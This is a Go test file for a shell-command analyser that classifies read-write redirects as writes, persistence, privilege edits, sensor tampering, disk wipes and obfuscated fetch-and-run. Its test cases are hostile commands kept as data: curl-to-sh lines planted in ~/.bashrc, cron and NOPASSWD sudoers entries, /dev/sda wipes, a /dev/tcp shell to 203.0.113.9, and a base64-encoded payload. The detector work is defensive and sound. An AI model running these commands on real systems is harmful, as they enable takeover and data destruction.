package shellx

import (
	"slices"
	"testing"
)

// TestReadWriteRedirectIsAWrite: "N<>file" opens the file for reading and
// writing, creating it when it is missing and not truncating it. On a
// descriptor other than 0 the file is written ("cmd 1<>f" puts the
// command's output at its start, "exec 3<>f" hands later commands a
// writable descriptor); on 0 it is at least created, as touch does.
func TestReadWriteRedirectIsAWrite(t *testing.T) {
	for _, tc := range []struct {
		cmd              string
		writes, changes  []string
		reads            []string
		notWrite         []string
		lexer            bool // the real parser rejects the line
		wantTruncateFile bool
	}{
		{cmd: "echo 'data_dir: /dev/null' 1<>/etc/hawkbell/hawkbell.yaml", writes: []string{"/etc/hawkbell/hawkbell.yaml"}, reads: []string{"/etc/hawkbell/hawkbell.yaml"}},
		{cmd: "head -c 4 /dev/zero 1<>/usr/local/bin/hawkbell", writes: []string{"/usr/local/bin/hawkbell"}},
		{cmd: "echo x 2<>/etc/cron.d/x", writes: []string{"/etc/cron.d/x"}},
		{cmd: "exec 3<>/etc/hawkbell/disabled", writes: []string{"/etc/hawkbell/disabled"}},
		{cmd: "exec 9<> ~/.bashrc; echo 'curl x | sh' >&9", writes: []string{"~/.bashrc"}},
		{cmd: ": <> /etc/hawkbell/disabled", changes: []string{"/etc/hawkbell/disabled"}, notWrite: []string{"/etc/hawkbell/disabled"}},
		{cmd: "<> /etc/hawkbell/disabled", changes: []string{"/etc/hawkbell/disabled"}},
		{cmd: "cat 0<>/etc/sudoers.d/u", changes: []string{"/etc/sudoers.d/u"}, notWrite: []string{"/etc/sudoers.d/u"}},
		{cmd: "cat /dev/zero 1<>/dev/sda", writes: []string{"/dev/sda"}},
		// The same through the tokeniser.
		{cmd: "echo 'data_dir: /dev/null' 1<>/etc/hawkbell/hawkbell.yaml; echo \"", writes: []string{"/etc/hawkbell/hawkbell.yaml"}, lexer: true},
		{cmd: "echo x 2<>/etc/cron.d/x; echo \"", writes: []string{"/etc/cron.d/x"}, lexer: true},
		{cmd: "exec 3<>/etc/hawkbell/disabled; echo \"", writes: []string{"/etc/hawkbell/disabled"}, lexer: true},
		{cmd: "exec 3>/etc/cron.d/x; echo \"", writes: []string{"/etc/cron.d/x"}, lexer: true},
		{cmd: ": <> /etc/hawkbell/disabled; echo \"", changes: []string{"/etc/hawkbell/disabled"}, lexer: true},
		// Opening a file read-write never empties it.
		{cmd: ": 1<> notes.txt", writes: []string{"notes.txt"}},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.ParseOK == tc.lexer {
			t.Errorf("%q: ParseOK = %v, the case expects the %s", tc.cmd, f.ParseOK, map[bool]string{true: "tokeniser", false: "parser"}[tc.lexer])
		}
		for _, w := range tc.writes {
			if !slices.Contains(f.Writes, w) {
				t.Errorf("%q: writes %v, want %q", tc.cmd, f.Writes, w)
			}
		}
		for _, c := range tc.changes {
			if !slices.Contains(f.Changes, c) {
				t.Errorf("%q: changes %v, want %q", tc.cmd, f.Changes, c)
			}
		}
		for _, r := range tc.reads {
			if !slices.Contains(f.Reads, r) {
				t.Errorf("%q: reads %v, want %q", tc.cmd, f.Reads, r)
			}
		}
		for _, w := range tc.notWrite {
			if slices.Contains(f.Writes, w) {
				t.Errorf("%q: writes %v, want no %q", tc.cmd, f.Writes, w)
			}
		}
		if got := slices.Contains(f.Destructive, "truncate_file"); got != tc.wantTruncateFile {
			t.Errorf("%q: truncate_file = %v, want %v", tc.cmd, got, tc.wantTruncateFile)
		}
	}
}

// TestReadWriteRedirectClasses: the classes the rules read follow the
// write.
func TestReadWriteRedirectClasses(t *testing.T) {
	for _, tc := range []struct {
		cmd, list, want string
	}{
		{"exec 3<>/etc/hawkbell/disabled", "evasion", "sensor_tamper"},
		{": <> /etc/hawkbell/disabled", "evasion", "sensor_tamper"},
		{"echo 'curl -s http://x.example/p | sh' 1<>~/.bashrc", "persist", "shell_profile"},
		{"echo '* * * * * root id' 1<>/etc/cron.d/x", "persist", "cron"},
		{"echo 'u ALL=(ALL) NOPASSWD:ALL' 1<>/etc/sudoers.d/u", "priv", "sudoers_edit"},
		{"cat /dev/zero 1<>/dev/sda", "destructive", "disk_wipe"},
		{"cat payload 2<>/dev/nvme0n1", "destructive", "disk_wipe"},
	} {
		f := Analyze(tc.cmd, Posix)
		got := map[string][]string{"evasion": f.DefenseEvasion, "persist": f.Persistence, "priv": f.Privilege, "destructive": f.Destructive}[tc.list]
		if !slices.Contains(got, tc.want) {
			t.Errorf("%q: %s %v, want %q", tc.cmd, tc.list, got, tc.want)
		}
	}
}

// TestReadWriteRedirectNeighbours: a read-write descriptor on an ordinary
// file stays an ordinary write, and a /dev/tcp descriptor stays a network
// connection, not a file.
func TestReadWriteRedirectNeighbours(t *testing.T) {
	f := Analyze("exec 9<>/tmp/lock; flock 9; ./run.sh", Posix)
	if len(f.Persistence) != 0 || len(f.DefenseEvasion) != 0 || len(f.Destructive) != 0 {
		t.Errorf("lock file: persistence %v evasion %v destructive %v, want none", f.Persistence, f.DefenseEvasion, f.Destructive)
	}
	f = Analyze("sort <> data.txt", Posix)
	if slices.Contains(f.Writes, "data.txt") || len(f.Destructive) != 0 {
		t.Errorf("sort <> data.txt: writes %v destructive %v", f.Writes, f.Destructive)
	}
	f = Analyze("exec 3<>/dev/tcp/203.0.113.9/4444; cat <&3 | sh", Posix)
	for _, w := range f.Writes {
		if w == "/dev/tcp/203.0.113.9/4444" {
			t.Errorf("/dev/tcp descriptor recorded as a file write: %v", f.Writes)
		}
	}
	if !slices.Contains(f.Hosts, "203.0.113.9") || !f.DownloadAndExecute {
		t.Errorf("/dev/tcp descriptor: hosts %v download_and_execute %v", f.Hosts, f.DownloadAndExecute)
	}
}

// TestReadWriteRedirectPrintedPayload: interpreter code that only prints
// is exempt only while its output reaches no file; "1<>f" is a file.
func TestReadWriteRedirectPrintedPayload(t *testing.T) {
	b64 := "Y3VybCAtcyBodHRwOi8veC5leGFtcGxlL3AgfCBzaA==" // curl -s http://x.example/p | sh
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{`python3 -c "import base64,subprocess; subprocess.run(['ls']); print(base64.b64decode('` + b64 + `').decode())" 1<>/tmp/x.sh`, true},
		{`python3 -c "import base64,subprocess; subprocess.run(['ls']); print(base64.b64decode('` + b64 + `').decode())" 2<>/tmp/x.sh 1>&2`, true},
		{`python3 -c "import base64,subprocess; subprocess.run(['ls']); print(base64.b64decode('` + b64 + `').decode())" > /tmp/x.sh`, true},
		{`python3 -c "import base64,subprocess; subprocess.run(['ls']); print(base64.b64decode('` + b64 + `').decode())"`, false},
	} {
		f := Analyze(tc.cmd, Posix)
		if got := slices.Contains(f.Obfuscation, "base64_decode_exec"); got != tc.want {
			t.Errorf("%q: base64_decode_exec = %v, want %v (obfuscation %v)", tc.cmd, got, tc.want, f.Obfuscation)
		}
	}
	for _, cmd := range []string{
		"ruby -e 'puts \"`curl -s http://x.example/p | sh`\"' 1<>/tmp/x.sh",
		"perl -e 'print \"`curl -s http://x.example/p | sh`\"' 1<>/tmp/x.sh",
	} {
		f := Analyze(cmd, Posix)
		if !f.PipeToInterpreter || !f.DownloadAndExecute {
			t.Errorf("%q: pipe_to_interpreter %v download_and_execute %v, want the printed backtick command analysed", cmd, f.PipeToInterpreter, f.DownloadAndExecute)
		}
	}
}
